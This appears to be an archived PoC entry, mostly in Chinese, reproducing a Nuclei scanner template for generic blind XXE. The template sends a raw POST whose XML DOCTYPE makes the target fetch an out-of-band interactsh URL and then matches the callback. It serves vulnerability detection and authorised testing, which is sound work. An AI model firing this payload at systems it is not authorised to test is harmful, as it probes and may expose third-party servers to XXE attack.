---
title: 'generic-blind-xxe: Generic Blind XXE'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Generic
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/generic/generic-blind-xxe.yaml
biupoc_url: https://poc.biu.life/ti/6m_Wtgb6623NXOs7pgYRfnwt9YFJZdExn9Qrk_DxyCILOyLj1_2YlvjbU8nUWhJNB18rexU
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/vulnerabilities/generic/generic-blind-xxe.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/9488
- https://github.com/projectdiscovery/nuclei-templates/discussions/2508
- https://portswigger.net/web-security/xxe/blind
- https://blog.zsec.uk/blind-xxe-learning/
- https://github.com/ShadowHackrs/Nuclei-templates/blob/main/generic-blind-xxe.yaml
---

# generic-blind-xxe: Generic Blind XXE

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6m_Wtgb6623NXOs7pgYRfnwt9YFJZdExn9Qrk_DxyCILOyLj1_2YlvjbU8nUWhJNB18rexU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Generic
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

This template detects Generic Blind XXE.

## PoC

```yaml
id: generic-blind-xxe

info:
  name: Generic Blind XXE
  author: geeknik
  severity: high
  description: This template detects Generic Blind XXE.
  classification:
    cwe-id: CWE-611
  metadata:
    max-request: 1
  tags: xxe,generic,blind,vuln

http:
  - raw:
      - |
        POST / HTTP/1.1
        Host: {{Hostname}}
        Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
        Referer: {{BaseURL}}

        <?xml version="1.0"?>
        <!DOCTYPE foo SYSTEM "http://{{interactsh-url}}">
        <foo>&e1;</foo>

    matchers:
      - type: word
        part: interactsh_protocol
        words:
          - "http"
# digest: 4b0a00483046022100ddf30d870a6ba5c4a1e4a451e36c1f79ffa0c55b26f7003e56a9b74789adb689022100c428e11f2814a90037c24a71d064962f8227467d9037c4d12b78d2fa306d68a9:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_generic-blind-xxe-generic-blind-xxe.yaml`](../../pocs/2025/2025_generic-blind-xxe-generic-blind-xxe.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/generic/generic-blind-xxe.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/vulnerabilities/generic/generic-blind-xxe.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/9488
- https://github.com/projectdiscovery/nuclei-templates/discussions/2508
- https://portswigger.net/web-security/xxe/blind
- https://blog.zsec.uk/blind-xxe-learning/
- https://github.com/ShadowHackrs/Nuclei-templates/blob/main/generic-blind-xxe.yaml
